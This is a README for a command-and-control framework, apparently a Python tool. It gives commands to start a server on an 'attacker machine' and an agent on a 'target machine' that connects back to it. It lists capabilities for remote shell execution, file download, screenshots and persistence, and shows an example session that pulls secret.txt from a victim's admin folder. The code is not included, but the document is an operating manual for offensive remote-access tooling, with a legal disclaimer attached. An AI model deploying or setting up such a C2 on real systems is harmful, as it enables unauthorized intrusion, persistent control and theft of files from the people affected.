# C2 Framework - Command & Control

**⚠️ FOR AUTHORIZED PENETRATION TESTING ONLY ⚠️**

## Quick Start

### 1. Start Server (Attacker Machine)
```bash
python c2_server.py --port 8080
```

### 2. Run Agent (Target Machine)
```bash
python c2_agent.py <SERVER_IP> --port 8080
```

---

## Server Commands

### Session Management
| Command | Description |
|---------|-------------|
| `agents` / `list` | List connected agents |
| `use <id>` | Select agent (by index or ID) |
| `back` | Deselect current agent |
| `kill <id>` | Disconnect agent |

### Agent Commands (after `use`)
| Command | Description |
|---------|-------------|
| `shell <cmd>` | Execute shell command |
| `<any command>` | Runs as shell if agent selected |
| `sysinfo` | Get system information |
| `pwd` | Print working directory |
| `cd <path>` | Change directory |
| `ls` / `dir` | List directory |
| `ps` | List processes |
| `download <file>` | Download file from agent |
| `upload <src> <dst>` | Upload file to agent |
| `screenshot` | Take screenshot |
| `persist` | Install persistence |

### Other
| Command | Description |
|---------|-------------|
| `help` | Show help |
| `clear` | Clear screen |
| `exit` | Shutdown server |

---

## Features

- ✅ Multi-agent support
- ✅ Interactive CLI interface
- ✅ Remote shell execution
- ✅ File upload/download
- ✅ System enumeration
- ✅ Process listing
- ✅ Screenshots (requires Pillow)
- ✅ Persistence mechanisms
- ✅ Auto-reconnect

---

## Example Session

```
C2> agents
╔════╦═══════════════════════╦════════════════╦═════════════╗
║ ID ║ Address               ║ Hostname       ║ User        ║
╠════╬═══════════════════════╬════════════════╬═════════════╣
║ 0  ║ 192.168.1.50:54321    ║ TARGET-PC      ║ admin       ║
╚════╩═══════════════════════╩════════════════╩═════════════╝

C2> use 0
[SUCCESS] Selected agent: 192.168.1.50:54321

C2(TARGET-PC)> whoami
target-pc\admin

C2(TARGET-PC)> sysinfo
{
  "hostname": "TARGET-PC",
  "user": "admin",
  "os": "Windows 10"
}

C2(TARGET-PC)> download C:\Users\admin\secret.txt
```

---

## Legal Warning

This tool is for **authorized security testing only**. Unauthorized access to computer systems is a **federal crime** under:
- Computer Fraud and Abuse Act (CFAA)
- UK Computer Misuse Act
- Similar laws worldwide

**Always obtain written authorization before testing.**
